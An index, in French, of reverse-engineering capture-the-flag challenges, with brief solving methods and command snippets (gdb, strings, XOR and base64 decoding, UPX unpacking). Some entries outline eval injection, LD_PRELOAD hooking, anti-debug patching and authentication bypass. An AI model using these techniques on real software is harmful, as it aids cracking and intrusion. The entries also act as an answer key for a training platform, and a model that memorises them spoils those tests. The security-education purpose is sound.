  - `Le buffer est **4 caractères du mot de passe + 8 octets constants propres au groupe**, répète :`
  - `Avec `D1v1` + `AAAA`x3, le payload complet est`
  - ``hlt`, `syscall`...) et les sauts, qui quittent le buffer.`
  - `$ nc <host> <port>`
  - `- Chercher un mot de passe qui rend un hash executable se ramene à un problème d'**assemblage`

## asm2 — reverse-engineering #16
- Méthode : boucle additive
- Énoncé : > What does asm2(0x4,0x1f) return? Submit the flag as a hexadecimal value (starting with '0x'). NOTE: Your submission for this question will NOT be in the normal flag format. [Source](https://challenge-files.cylabacademy.net/library/5ec32e278f00879ac28fb9cf32d29244691a853a31841547ec65e852209b4de2/te

## ARMssembly 0 — reverse-engineering #160
- Méthode : maximum de deux entiers (assembleur ARM)
- Technique : maximum de deux entiers (assembleur ARM).
- Énoncé : > What integer does this program print? > > Flag format: <REDACTED> -> (hex, lowercase, no 0x, and 32 bits. ex. 5614267 would be <REDACTED>) > Use arguments a and b: 2432642318 and 3919355441 > > File: [chall.S](https://challenge-files.cylabacademy.net/library/2e35e45fd47d149686449281d5fd458e483f479

## droids4 — reverse-engineering #17
- Méthode : emulation du StringBuilder + XOR natif
- Énoncé : > Reverse the pass, patch the file, get the flag. Check out this [file](https://challenge-files.cylabacademy.net/library/6a4e0bef83d40ea9121009c5ae6a5230e06eb011eef934798704fa66bcfc84f0/four.apk).
  - `Méthode : **emulation du StringBuilder + XOR natif**.`

## gogo — reverse-engineering #171
- Méthode : XOR de deux tableaux 32 octets + cassage MD5 de la seconde étape (ambush)
- Énoncé : > enter_password (Go statique 32 bits) + service host:port
  - `Méthode : **XOR de deux tableaux 32 octets + cassage MD5 de la seconde étape (ambush)**.`

## crackme-py — reverse-engineering #175
- Méthode : ROT47
- Technique : ROT47.
- Énoncé : > [crackme_gen.py](https://challenge-files.cylabacademy.net/library/bb1b40a7f19667aef0011b9d5d28b8379f06edb9244e75fd9cab306f3f1a3a16/crackme_gen.py)

## ARMssembly 4 — reverse-engineering #183
- Méthode : interpretation à la main d'un .S ARM
- Énoncé : > What integer does this program print? > > Flag format: <REDACTED> -> (hex, lowercase, no 0x, and 32 bits. ex. 5614267 would be <REDACTED>) > Use argument a: 965270072 > > File: [chall_4.S](https://challenge-files.cylabacademy.net/library/2cbe7696e34dc7289d3f5843182804ee684517ee7d29cfa354c057a742b2

## asm1 — reverse-engineering #20
- Méthode : exécution mentale de l'assembleur
- Énoncé : > What does asm1(0x3ac) return? Submit the flag as a hexadecimal value (starting with '0x'). NOTE: Your submission for this question will NOT be in the normal flag format. [Source](https://challenge-files.cylabacademy.net/library/3092741d30520956c5a7e9586f5e3bd44a0471b713081c233b72c5378029e5d1/test.

## riscy business — reverse-engineering #219
- Méthode : RC4 avec clé = les 8 premiers octets de l'entrée
- Énoncé : > Try not to take too many riscs when finding the flag.

## breadth — reverse-engineering #220
- Méthode : diff de deux binaires (v1/v2)
- Énoncé : > Surely this is what people mean when they say "horizontal scaling," right? > TOP SECRET INFO: > Our operatives managed to exfiltrate an in-development version of this > challenge, where the function with the real flag had a mistake in it. Can > you help us get the flag?

## MATRIX — reverse-engineering #221
- Méthode : VM custom + BFS labyrinthe
- Énoncé : > nc mars.cylabacademy.net 31259
  - `> nc mars.cylabacademy.net 31259`

## not crypto — reverse-engineering #222
- Méthode : hook LD_PRELOAD sur memcmp
- Énoncé : > there's crypto in here but the challenge is not crypto... 🤔

## droids3 — reverse-engineering #23
- Méthode : deobfuscation native : XOR répétitif dans sumac()
- Énoncé : > Find the pass, get the flag. Check out this [file](https://challenge-files.cylabacademy.net/library/c8a2cd6f04055f131f993078858e1815c3ce64b0e22ed7ed7245dc9a64981270/three.apk).
  - `Méthode : **deobfuscation native : XOR répétitif dans sumac()**.`

## Forky — reverse-engineering #24
- Méthode : analyse de fork + mmap partage
- Énoncé : > In [this program](https://challenge-files.cylabacademy.net/library/e8aafd2ba3450ace9c914479a665682e6a98f66ea9eeade3941c4b9a3083f53b/vuln), identify the last integer value that is passed as parameter to the function doNothing().

## Bbbbloat — reverse-engineering #255
- Méthode : cmp immediat dans le desassemblage
- Énoncé : > Can you get the flag? > Reverse engineer this [binary](https://challenge-files.cylabacademy.net/library/797bac900bf1cc3c89e751bd6e171896ab95b4527c97f9a7879276bba5661f80/bbbbloat).

## bloat.py — reverse-engineering #256
- Méthode : obfuscation par indices
- Énoncé : > Can you get the flag? > Run this [Python program](https://challenge-files.cylabacademy.net/library/ec210162639a40cca7b4d644dccdc74d1917ae7395bb122e28e02bf01e957279/bloat.flag.py) in the same directory > as this [encrypted flag](https://challenge-files.cylabacademy.net/library/ec210162639a40cca7b4d
  - `> Run this [Python program](https://challenge-files.cylabacademy.net/library/ec210162639a40cca7b4d644dccdc74d1917ae7395bb122e28e02bf01e957279/bloat.flag.py) in the same directory`

## file-run1 — reverse-engineering #266
- Méthode : exécution directe
- Énoncé : > A program has been provided to you, what happens if you try to run it on the > command line? > Download the program [here](https://challenge-files.cylabacademy.net/library/4cb47d716d0004f01f73bbcc894465736c68b3c2d78e32c622e5a63c2bcb885e/run).
  - `Le programme affiche le flag quand on l'exécute : `chmod +x run && ./run`.`

## file-run2 — reverse-engineering #267
- Méthode : exécution avec argument
- Énoncé : > Another program, but this time, it seems to want some input. What happens if > you try to run it on the command line with input "Hello!"? > Download the program [here](https://challenge-files.cylabacademy.net/library/91e81bb7648674261d1bde25fe941741961c7363343913199c60928f9179788e/run).

## Fresh Java — reverse-engineering #271
- Méthode : charAt extraits du bytecode
- Énoncé : > Can you get the flag? > Reverse engineer this [Java program](https://challenge-files.cylabacademy.net/library/8a49236ebd176634e844de1f01d33adf9d0185836ef578fd72b168e513a4eabc/KeygenMe.class).

## GDB Test Drive — reverse-engineering #273
- Méthode : saut par-dessus le sleep
- Énoncé : > Can you get the flag? > Download this [binary](https://challenge-files.cylabacademy.net/library/37a3037cc617e25371d3529e74304830bd22988c8c2f2b39e4355fc6781ac402/gdbme). > > Here's the test drive instructions: > - `$ chmod +x gdbme` > - `$ gdb gdbme` > - `(gdb) layout asm` > - `(gdb) break *(main+9
  - `> - `$ chmod +x gdbme``
  - `> - `$ gdb gdbme``
  - `> - `(gdb) layout asm``
  - `> - `(gdb) break *(main+99)``
  - `> - `(gdb) run``
  - `> - `(gdb) jump *(main+104)``

## Keygenme — reverse-engineering #276
- Méthode : extraction de la chaîne attendue par gdb
- Énoncé : > Can you get the flag? > Reverse engineer this [binary](https://challenge-files.cylabacademy.net/library/009110ef5a20e8a871ba44673564d33a64949e795c2e9b5f72536dc91278916f/keygenme).
  - `Méthode : **extraction de la chaîne attendue par gdb**.`

## patchme.py — reverse-engineering #287
- Méthode : mot de passe en clair dans le source
- Technique : mot de passe en clair dans le source.
- Énoncé : > Can you get the flag? > Run this [Python program](https://challenge-files.cylabacademy.net/library/03e3d565d2a5ba4d35655f5db9b98375f6f920521b3d5c33f6018b63f6f77e12/patchme.flag.py) in the same directory > as this [encrypted flag](https://challenge-files.cylabacademy.net/library/03e3d565d2a5ba4d356
  - `> Run this [Python program](https://challenge-files.cylabacademy.net/library/03e3d565d2a5ba4d35655f5db9b98375f6f920521b3d5c33f6018b63f6f77e12/patchme.flag.py) in the same directory`

## Safe Opener — reverse-engineering #294
- Méthode : base64 dans la source Java
- Technique : base64 dans la source Java.
- Énoncé : > Can you open this safe? > I forgot the key to my safe but this [program](https://challenge-files.cylabacademy.net/library/607b4b8ff5398b4844e4c669686ada9e9535afb5440487266e4895f768af4683/SafeOpener.java) > is supposed to help me with retrieving the lost key. Can you help me unlock my > safe? > > P
  - `Méthode : **base64 dans la source Java**.`
  - `Technique : base64 dans la source Java.`

## unpackme — reverse-engineering #313
- Méthode : UPX + cmp immediat
- Énoncé : > Can you get the flag? > Reverse engineer this [binary](https://challenge-files.cylabacademy.net/library/1866752fd42f8e5c56036336e3260fc55ecc5a7e2b64539dd0bf48889eb9b03c/unpackme-upx).

## unpackme.py — reverse-engineering #314
- Méthode : Fernet decrypt puis lecture
- Technique : Fernet decrypt puis lecture.
- Énoncé : > Can you get the flag? > Reverse engineer this [Python program](https://challenge-files.cylabacademy.net/library/d78f54f4620ec8d4a6f17fa02080e00306f51d33831dd2ea2d1a1366905d3c47/unpackme.flag.py).
  - `> Reverse engineer this [Python program](https://challenge-files.cylabacademy.net/library/d78f54f4620ec8d4a6f17fa02080e00306f51d33831dd2ea2d1a1366905d3c47/unpackme.flag.py).`

## 318 — Wizardlike — Reverse Engineering — reverse-engineering #318
  - `- `0x401a6d` copie la carte du niveau dans un buffer de travail `0x5275a0` (c'est **lui** que lit la`

## No way out — reverse-engineering #361
- Méthode : challenge Unity : le flag se trouve dans le binaire/les ressources du jeu
- Énoncé : > fichiers du challenge

## Ready Gladiator 0 — reverse-engineering #368
- Méthode : warrior suicide
- Énoncé : > Can you make a CoreWars warrior that always loses, no ties?

## Ready Gladiator 1 — reverse-engineering #369
- Méthode : Dwarf bomber
- Énoncé : > Can you make a CoreWars warrior that wins?

## Ready Gladiator 2 — reverse-engineering #370
- Méthode : CoreWars : warrior Gnat qui bat l'Imp 100/100
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## Reverse — reverse-engineering #372
- Méthode : strings sur le binaire
- Technique : strings sur le binaire.
- Énoncé : > Try reversing this file? Can ya? > I forgot the password to this [file](https://challenge-files.cylabacademy.net/library/2f51a2cb66ce0d8c03c1bef7ba043a64f77bddc9ab55c44a2584c63cadcc69da/ret). Please find it for me?
  - `Méthode : **strings sur le binaire**.`
  - `Technique : strings sur le binaire.`
  - ``strings` est souvent suffisant : le flag est en clair dans le binaire.`

## SafeOpener — reverse-engineering #375
- Méthode : javap/strings sur .class
- Technique : javap/strings sur .class.
- Énoncé : > What can you do with this file? > I forgot the key to my safe but this [file](https://challenge-files.cylabacademy.net/library/867399a60e44754a85257c7eb1afa26731c73afa90daafcd4779710c9fa4a05e/SafeOpener.class) is supposed to help me with retrieving the lost key. Can you help me unlock my safe?
  - `Méthode : **javap/strings sur .class**.`
  - `Technique : javap/strings sur .class.`

## timer — reverse-engineering #381
- Méthode : unzip APK + grep dex
- Énoncé : > You will find the flag after analysing this apk > Download [here](https://challenge-files.cylabacademy.net/library/b31248aec6287cbe220d0dbfa55e216b87e6175b3561d441062bfdd018f3cacc/timer.apk).

## Virtual Machine 0 — reverse-engineering #385
- Méthode : ratio d'engrenages LEGO -> hex -> ASCII

## Virtual Machine 1 — reverse-engineering #386
- Méthode : ratio compose d'engrenages (7
- Énoncé : > nc xebec.cylabacademy.net 12383
  - `> nc xebec.cylabacademy.net 12383`

## ASCII FTW — reverse-engineering #389
- Méthode : desassemblage (mov immediats)
- Énoncé : > This program has constructed the flag using hex ascii values. Identify the flag text by disassembling the program. > You can download the file from [here](https://challenge-files.cylabacademy.net/library/60ac124e46a3c8894d62ac83ba929cdebd78f28658dc91611d4aae76ad1cb41a/asciiftw).
  - ``objdump -d -M intel` sur main montre une serie de `mov BYTE PTR [rbp-0x..], 0x..` : chaque octet est une lettre du flag en ASCII. On lit la sequence et on decode.`

## Need For Speed — reverse-engineering #39
- Méthode : patch alarm(1) + remplacement de calculate_key par la constante retournee
- Énoncé : > need-for-speed (ELF 64 bits PIE)

## Bit-O-Asm-1 — reverse-engineering #391
- Méthode : lecture de mov eax,0x30
- Technique : lecture de mov eax,0x30.
- Énoncé : > Can you figure out what is in the `eax` register? Put your answer in the > academy flag format: `<REDACTED>` where `n` is the contents of the `eax` > register in the decimal number base. If the answer was `0x11` your flag would > be `<REDACTED>`. > Download the assembly dump [here](https://challen

## Bit-O-Asm-2 — reverse-engineering #392
- Méthode : mov [rbp-4],0x9fe1a puis mov eax
- Technique : mov [rbp-4],0x9fe1a puis mov eax.
- Énoncé : > Can you figure out what is in the `eax` register? Put your answer in the > academy flag format: `<REDACTED>` where `n` is the contents of the `eax` > register in the decimal number base. If the answer was `0x11` your flag would > be `<REDACTED>`. > Download the assembly dump [here](https://challen

## Bit-O-Asm-3 — reverse-engineering #393
- Méthode : imul 4 + 0x1f5
- Technique : imul 4 + 0x1f5.
- Énoncé : > Can you figure out what is in the `eax` register? Put your answer in the > academy flag format: `<REDACTED>` where `n` is the contents of the `eax` > register in the decimal number base. If the answer was `0x11` your flag would > be `<REDACTED>`. > Download the assembly dump [here](https://challen

## Bit-O-Asm-4 — reverse-engineering #394
- Méthode : cmp 0x2710 puis sub 0x65
- Technique : cmp 0x2710 puis sub 0x65.
- Énoncé : > Can you figure out what is in the `eax` register? Put your answer in the > academy flag format: `<REDACTED>` where `n` is the contents of the `eax` > register in the decimal number base. If the answer was `0x11` your flag would > be `<REDACTED>`. > Download the assembly dump [here](https://challen

## GDB baby step 1 — reverse-engineering #395
- Méthode : mov eax,0x86342
- Technique : mov eax,0x86342.
- Énoncé : > Can you figure out what is in the `eax` register at the end of the `main` > function? Put your answer in the academy flag format: `<REDACTED>` where `n` is > the contents of the `eax` register in the decimal number base. If the answer > was `0x11` your flag would be `<REDACTED>`. > Disassemble [th
  - `> Disassemble [this](https://challenge-files.cylabacademy.net/library/03b038548e2a34973bde05a78fadc1f09467a1d03ffbfb9e4b48bd44e87c0e70/debugger0_a).`

## GDB baby step 2 — reverse-engineering #396
- Méthode : boucle additive
- Technique : boucle additive.
- Énoncé : > Can you figure out what is in the `eax` register at the end of the `main` > function? Put your answer in the academy flag format: `<REDACTED>` where `n` is > the contents of the `eax` register in the decimal number base. If the answer > was `0x11` your flag would be `<REDACTED>`. > Debug [this](ht

## GDB baby step 3 — reverse-engineering #397
- Méthode : octets little-endian de 0x2262c96b
- Technique : octets little-endian de 0x2262c96b.
  - `> using the GDB command `x/4xb addr`. The flag is the four bytes as they are`

## GDB baby step 4 — reverse-engineering #398
- Méthode : imul eax,eax,0x3269
- Technique : imul eax,eax,0x3269.
- Énoncé : > `main` calls a function that multiplies `eax` by a constant. The flag for this > challenge is that constant in decimal base. If the constant you find is 0x1000, > the flag will be `<REDACTED>`. > Debug [this](https://challenge-files.cylabacademy.net/library/5c4fe0af7766d02123d4ebea4a32b3b461fc6c59

## Picker I — reverse-engineering #400
- Méthode : eval(user_input+'()')
- Énoncé : > This service can provide you with a random number, but can it do anything else?

## Picker II — reverse-engineering #401
- Méthode : contournement du filtre par concaténation
- Énoncé : > Can you figure out how this program works to get the flag?

## Picker III — reverse-engineering #402
- Méthode : reecriture de func_table
- Énoncé : > Can you figure out how this program works to get the flag?

## Classic Crackme 0x100 — reverse-engineering #409
- Méthode : inversion d'un Caesar par position
- Énoncé : > A classic Crackme. Find the password, get the flag! > > Binary can be downloaded [here](https://challenge-files.cylabacademy.net/library/f0eedad5a5dd920d309ff37bd28b097ed48e764e72b8720389eaa6e247a2bd18/crackme100). > > Crack the Binary file locally and recover the password. Use the same password o

## FactCheck — reverse-engineering #416
- Méthode : evaluation statique des append conditionnels
- Énoncé : > This binary is putting together some important piece of information... Can you uncover that information? > > Examine this [file](https://challenge-files.cylabacademy.net/library/e4fca72f5291fff942a3454ae5c143bd0d23ea12eeb4466db379053a770a4fe1/bin). Do you understand its inner workings?

## packer — reverse-engineering #421
- Méthode : upx -d puis strings hex
- Énoncé : > Reverse this linux executable? > > [binary](https://challenge-files.cylabacademy.net/library/41031ff5dea80688db22b2a9cf75b4e8cfee92b35d3e107a6cb324126c7cc312/out)
  - `Méthode : **upx -d puis strings hex**.`

## weirdSnake — reverse-engineering #428
- Méthode : bytecode Python -> XOR
- Énoncé : > I have a friend that enjoys coding and he hasn't stopped talking about a snake recently > > He left this [file](https://challenge-files.cylabacademy.net/library/9945a1a2554281f0f3cc1c794ca01791743456f2f7182b049c7434cac253c06d/snake) on my computer and dares me to uncover a secret phrase from it. C
  - `Méthode : **bytecode Python -> XOR**.`

## WinAntiDbg0x100 — reverse-engineering #429
- Méthode : anti-debug Windows : patch de IsDebuggerPresent + debogueur ctypes maison
- Énoncé : > WinAntiDbg0x100.exe (zip, mdp academy)

## 430 — WinAntiDbg0x200 — Reverse Engineering — reverse-engineering #430
  - `FLAG = CONFIG_BUFFER + i + 1; // 0x40c3d4 = buffer + size + 1`
  - `$ python3 _z_430_emu.py u300.exe config.bin 402bc0 402cb0 40c3d8 40c3d0 40c3d4`

## 431 — WinAntiDbg0x300 — Reverse Engineering — reverse-engineering #431
  - `$ python3 _z_430_emu.py u300.exe config.bin 402bc0 402cb0 40c3d8 40c3d0 40c3d4`

## vault-door-6 — reverse-engineering #45
- Méthode : XOR 0x55 sur chaque octet
- Technique : XOR 0x55 sur chaque octet.
- Énoncé : > This vault uses an XOR encryption scheme. > The source code for this vault is here: [VaultDoor6.java](https://challenge-files.cylabacademy.net/library/f74bad5646880403f8b364bb3da986a55ce6205a7b95b5760599dda4cf8761cd/VaultDoor6.java)
  - `> This vault uses an XOR encryption scheme.`
  - `Méthode : **XOR 0x55 sur chaque octet**.`
  - `Technique : XOR 0x55 sur chaque octet.`

## 451 — Binary Instrumentation 1 — Reverse Engineering — reverse-engineering #451
- Énoncé : > I have been learning to use the Windows API to do cool stuff! Can you wake up my program to get the flag? > > Download the exe [here](https://challenge-files.cylabacademy.net/library/b707862077450010bce3c050b139b7c00762859eb94eea5db8eded717a6318d0/bininst1.zip). Unzip the archive with the password
  - `Le payload est un PE32+ de 2,3 Mo (19 sections, `.text` de 0xb39f8) : le vrai programme.`
  - `Dans le payload décompressé, une simple passe `strings` donne :`
  - `Le flag est encodé en base64 → `<REDACTED>`.`
  - `Un scan systématique des chaînes base64 du payload confirme (et évite de rater une variante) :`

## 452 — Binary Instrumentation 2 — Reverse Engineering — reverse-engineering #452
- Énoncé : > I've been learning more Windows API functions to do my bidding. Hmm... I swear this program was supposed to create a file and write the flag directly to the file. Can you try and intercept the file writing function to see what went wrong? > > Download the exe [here](https://challenge-files.cylabac
  - `Le payload est un binaire C++ (chaînes `basic_filebuf`, `random_device`, `VirtualProtect failed…`).`
  - `Le flag y est stocké en **base64** ; `_z_bi_b64.py` (scan de toutes les runs base64 puis recherche`
  - `la chaîne est en clair (encodée base64) dans le binaire — l'interception `WriteFile` de l'énoncé`

## perplexed — reverse-engineering #458
- Méthode : inversion d'une permutation de bits comparee octet par octet
- Énoncé : > https://challenge-files.cylabacademy.net/library/.../perplexed

## Tap into Hash — reverse-engineering #466
- Méthode : déchiffrement XOR du blockchain
- Énoncé : > Can you make sense of this source code file and write a function that will decode the given encrypted file content? > Find the encrypted file [here](https://challenge-files.cylabacademy.net/library/e6633c386f37056f8c7173364a60cd48236fb1e99e10556725ec2c0c39614e02/enc_flag). It might be good to anal
  - `Méthode : **déchiffrement XOR du blockchain**.`

## Chronohack — reverse-engineering #468
- Méthode : seed de PRNG base sur time.time()
- Énoncé : > nc xebec.cylabacademy.net <port>
  - `> nc xebec.cylabacademy.net <port>`

## Flag Hunters — reverse-engineering #472
- Méthode : injection au prompt Crowd
- Énoncé : > Lyrics jump from verses to the refrain kind of like a subroutine call. There's > a hidden refrain this program doesn't print by default. Can you get it to print > it? There might be something in it for you. > > The program's source code can be downloaded > [here](https://challenge-files.cylabacade
  - `Méthode : **injection au prompt Crowd**.`

## Quantum Scrambler — reverse-engineering #479
- Méthode : inversion tracee du scramble
- Énoncé : > We invented a new cypher that uses "quantum entanglement" to encode the flag. Do > you have what it takes to decode it?

## asm4 — reverse-engineering #5
- Méthode : lecture d'assemblee
- Énoncé : > What will asm4("academy_7749b") return? Submit the flag as a hexadecimal value (starting with '0x'). NOTE: Your submission for this question will NOT be in the normal flag format. [Source](https://challenge-files.cylabacademy.net/library/cd3273ea6a389e14e06d8ae09234577faaabb1148e0f17b8e927d63af05f

## M1n10n'5_53cr37 — reverse-engineering #528
- Méthode : flag en Base32 dans une string resource Android
- Énoncé : > https://challenge-files.cylabacademy.net/library/.../minions.apk

## Pico Bank — reverse-engineering #529
- Méthode : android apk reversing
- Énoncé : > Audit de l'application mobile Pico Bank ; les identifiants d'un utilisateur ont fuite.
  - `- Un APK expose ses constantes : `strings.xml` pour l'OTP, smali pour les montants.`

## B1ll_Gat35 — reverse-engineering #57
- Méthode : windows memory scan
- Énoncé : > Can you reverse this Windows Binary?

## vault-door-3 — reverse-engineering #60
- Méthode : inversion des permutations
- Technique : inversion des permutations.
- Énoncé : > This vault uses for-loops and byte arrays. > The source code for this vault is here: [VaultDoor3.java](https://challenge-files.cylabacademy.net/library/14bca593f597cbc6b521a3deb17bd94a81c603c8cdc801f0a6b41f89ec79e27f/VaultDoor3.java)

## droids2 — reverse-engineering #63
- Méthode : reassemblage smali + XOR natif (helper oregano)
- Énoncé : > Find the pass, get the flag. Check out this [file](https://challenge-files.cylabacademy.net/library/b6c139c1154ec3424dbfb06907c1246c9578e6d68311ef8b9c98c0343ee356ad/two.apk).
  - `Méthode : **reassemblage smali + XOR natif (helper oregano)**.`

## vault-door-7 — reverse-engineering #65
- Méthode : depacking des 8 ints
- Technique : depacking des 8 ints.
- Énoncé : > This vault uses bit shifts to convert a password string into an array of integers. Hurry, agent, we are running out of time to stop Dr. Evil's nefarious plans! > The source code for this vault is here: [VaultDoor7.java](https://challenge-files.cylabacademy.net/library/0b641fa0e2b1af04fb2970b084257

## 697 — The Add/On Trap — reverse-engineering #697
- Énoncé : « What kind of information can an Add/On reach? Is it possible to exfiltrate them without you noticing? »
  - `- `key`, une chaîne base64 de 44 caractères se terminant par `=` :`
  - `Un commentaire du fichier ajoute que la clé doit faire « 32 url-safe base64 bytes ». La chaîne`
  - `python3 -c "import base64; print(base64.b64decode('cGljb0NURnt5b3UncmUgb24gdGhlIHJpZ2h0IHRyYX0='))"`
  - `python3 -c "import base64; print(len(base64.b64decode('cGljb0NURnt5b3UncmUgb24gdGhlIHJpZ2h0IHRyYX0=')))"`
  - `python3 - <<'PY'`
  - `pas la constante base64 du fichier.`
  - `confidentialité plus **HMAC-SHA256** pour l'intégrité, avec une clé de 32 octets encodée en base64`
  - `- **Le faux flag** : la constante base64 décodée ressemble à une réponse complète. Sa longueur de`
  - `ou un `curl` sur ce champ ne mène à rien.`
  - `- **Garder le padding `=`** de la clé : `Fernet()` exige une clé base64 de 32 octets décodés ;`

## 699 — Binary Instrumentation 3 — reverse-engineering #699
- Énoncé : « The executable was designed to write the flag but it seems like a few things went wrong. Can you find a way to get it to work? »
  - `Le programme crée bien `C:\random\output_flag.txt`, mais son contenu est illisible. Un `strings` sur`
  - `le fichier ne donne ni chaîne au format du flag, ni base64 crédible : la logique utile n'est pas sur`
  - `que l'on retrouve dans IDA sous le nom `sub_1400015A0`. Juste après l'expansion du payload, elle met`
  - `forme **base64**.`
  - `On repère l'appel qui précède immédiatement le transfert vers le payload : c'est le dernier instant où`
  - `python dump_payload.py`
  - `strings payload_dumped.exe | grep -i 'cGljb0'`
  - `base64. Il ne reste qu'à décoder le fragment repéré.`
  - `base64 émis par les constructeurs statiques du payload.`
  - `- **Le flag n'est pas en clair** : même un dump parfait donne du base64. Sans l'étape de décodage, on`

## 7 — vault-door-training — reverse-engineering #7
- Énoncé : Le laboratoire du Dr Evil est protégé par une série de portes blindées, chacune pilotée par un programme Java. Les agents n'ont pas récupéré les mots de passe, mais disposent du code source de la porte d'entraînement : `VaultDoorTraining.java`. L'indice précise que le mot de passe est visible dans l
  - `strings VaultDoorTraining.class | grep -i -E 'vault|access'`
  - `- **Croire à une obfuscation.** Aucune chaîne n'est construite dynamiquement ni encodée en base64 :`

## 700 — Binary Instrumentation 4 — reverse-engineering #700
- Énoncé : « The executable was designed to send the flag to someone. Are you that someone? »
  - `Une fois la clé « validée », le programme envoie le flag sur la socket, sous forme de chaîne base64.`
  - `echo '<blob_b64_affiche_par_ncat>' | base64 -d`
  - `base64, ce qui permet de recoller les fragments à la main.`

## vault-door-4 — reverse-engineering #71
- Méthode : decodage decimal/hex/octal/char
- Technique : decodage decimal/hex/octal/char.
- Énoncé : > This vault uses ASCII encoding for the password. > The source code for this vault is here: [VaultDoor4.java](https://challenge-files.cylabacademy.net/library/b21cf2891dc0aa8e13e806fc64fbf0a6f01d47760f7905540cf3a7139a3fc778/VaultDoor4.java)

## 717 — Silent Stream — reverse-engineering #717
- Énoncé : « We recovered a suspicious packet capture file that seems to contain a transferred file. The sender was kind enough to also share the script they used to encode and send it. Can you reconstruct the original file? »
  - `tshark -r packets.pcap -q -z conv,tcp`
  - ``tshark -r packets.pcap -T fields -e data` ou un `tcpdump -w` sur tout le fichier, puis de décoder`
  - `tshark -r packets.pcap -q -z follow,tcp,raw,0 > stream.txt`
  - `xxd -r -p silentstream.hex decoded.bin`
  - `python3 - <<'EOF'`
  - `Python écrirait un `ValueError` au moment de construire le `bytes`.`
  - `- **`xxd -r -p`** exige un hexadécimal pur, sans offset ni colonnes. Si le copier-coller contient des`

## asm3 — reverse-engineering #72
- Méthode : lecture d'assemblee x86
- Énoncé : > What does asm3(0xba75113d,0xdc9e1676,0xe2b51af6) return? Submit the flag as a hexadecimal value (starting with '0x'). NOTE: Your submission for this question will NOT be in the normal flag format. [Source](https://challenge-files.cylabacademy.net/library/ee7fbe47c75c8fb71e77f6d84d1a85101db3f80d5dd

## 731 — Gatekeeper — reverse-engineering #731
- Énoncé : « What's behind the numeric gate? You only get access if you enter the right kind of number. »
  - `chmod +x gatekeeper`
  - `Équivalent Python, plus lisible et plus facile à enchaîner :`

## 737 — JITFP — reverse-engineering #737
- Énoncé : « If we can crack the password checker on this remote host, we will be able to infiltrate deeper into this criminal organization. The catch is it only functions properly on the host on which we found it. »
  - `ssh <user>@<HOST> -p <PORT>`
  - `disassemble /r main`
  - `pour obtenir un offset stable (base lue dans `/proc/<pid>/maps`, ou `info proc mappings` sous gdb),`

## 745 — Hidden Cipher 1 — reverse-engineering #745
- Énoncé : > The flag is right in front of you, just slightly encrypted. Figure out the cipher and the key. Download the binary and the encoded flag.
  - `Une fois décompressé et chargé dans Ghidra, `main()` redevient lisible. La structure est simple :`
  - `La boucle est un XOR indexé :`
  - `sudo apt-get install -y upx-ucl`
  - `gdb -q ./hiddencipher`
  - `(gdb) break get_secret`
  - `(gdb) finish`
  - `(gdb) x/6xb $rax`
  - `Même chose dans CyberChef : `From Hex` si le fichier est un texte hexadécimal, puis `XOR` avec la clé saisie en hexadécimal et le motif `Standard` (répétition de la clé).`
  - `- **Lancer le binaire packé.** Un UPX non décompressé s'exécute normalement mais son code réel n'est visible qu'en mémoire : `strings` ne montre que le stub et rien d'utile.`

## 751 — Hidden Cipher 2 — reverse-engineering #751
- Énoncé : > The flag is right in front of you, kind of. You just need to solve a basic math problem to see it. > To get the real flag, you'll have to understand how that math answer is used.
  - `nc <HOST> <PORT>`
  - `On charge le binaire dans Ghidra (import, analyse automatique), puis on cherche la fonction appelée`
  - `from pwn import *`

## 754 — Autorev 1 — reverse-engineering #754
- Énoncé : > You think you can reverse engineer? Let's test out your speed. Connect to the server - it sends > you 20 binary files one at a time (1 second each) and you must extract the secret from each one.
  - `hexadécimal. Un `head -1` suivi d'un `xxd -r -p` reconstitue un ELF valide : le transport est de`
  - `l'hexadécimal brut, ni base64 ni archive.`
  - `nc <HOST> <PORT> | head -1 | xxd -r -p > /tmp/binary`
  - `objdump -d /tmp/binary | grep -A8 '<main>'`
  - `from pwn import *`
  - `- **Écrire chaque binaire sur disque.** `open()` puis `objdump` puis parsing dépassent la seconde`

## 761 — Bypass Me — reverse-engineering #761
- Énoncé : > Your task is to analyze and exploit a password-protected binary called `bypassme.bin`. The binary > performs input sanitation. Instead of guessing the password, reverse engineer or debug the program > to bypass the authentication logic and retrieve the hidden flag.
  - `> Your task is to analyze and exploit a password-protected binary called `bypassme.bin`. The binary`
  - `> to bypass the authentication logic and retrieve the hidden flag.`
  - `Le binaire est un exécutable **setuid** sur la machine distante, accessible en SSH avec le compte`
  - `codés en dur et les XOR un par un avec la clé fixe `0xAA` pour produire le mot de passe attendu :`
  - `1. **Statique** : décompiler avec Ghidra, relever les 12 octets, appliquer le XOR.`
  - `python3 - <<'EOF'`
  - `Même résultat en CyberChef : opération `From Hex` sur `D9DFDACFD88AD9CFC9DFD8CF`, puis `XOR` avec`
  - `passe en clair. Sous `gdb`, l'équivalent est `break strcmp` puis `x/s $rsi`.`
  - `ssh -p <PORT> ctf-player@<HOST>`
  - `Le XOR avec une clé constante est involutif : `b ^ k ^ k = b`. Le mot de passe est donc entièrement`

## 767 — Secure Password Database — reverse-engineering #767
- Énoncé : > A new password authentication program that even shows you the password you entered in the > database. Isn't that cool? Download `system.out` and recover what hash value it is actually > checking.
  - `> database. Isn't that cool? Download `system.out` and recover what hash value it is actually`
  - `strings -n 6 system.out | head -40`
  - `1. `calloc(1, 90)` — un buffer de 90 octets, remis à zéro ;`
  - `5. demande d'une valeur de hash, lue avec `strtoul` ;`
  - `6. comparaison du hash calculé et de la valeur saisie.`
  - `Le hash est produit par `make_secret()` : la fonction redécode les mêmes treize octets (même XOR`
  - ``0xAA`) dans un buffer neuf, écrit un octet nul à l'index 12, puis hache les douze octets ainsi`
  - `- la longueur demandée à l'étape 4 pilote un `printf` sur le buffer : en demandant plus que la`
  - `et un XOR `0xAA` suffit à les retrouver. C'est le « password shown in the database » de l'énoncé.`
  - `1. Ouvrir le binaire dans Ghidra (ou `objdump -d -M intel system.out`) et lire `main()`,`

## vault-door-5 — reverse-engineering #77
- Méthode : base64 puis URL-decode
- Technique : base64 puis URL-decode.
- Énoncé : > In the last challenge, you mastered octal (base 8), decimal (base 10), and hexadecimal (base 16) numbers, but this vault door uses a different change of base as well as URL encoding! > The source code for this vault is here: [VaultDoor5.java](https://challenge-files.cylabacademy.net/library/d08579
  - `Méthode : **base64 puis URL-decode**.`
  - `Technique : base64 puis URL-decode.`

## reverse_cipher — reverse-engineering #79
- Méthode : inversion de transformation
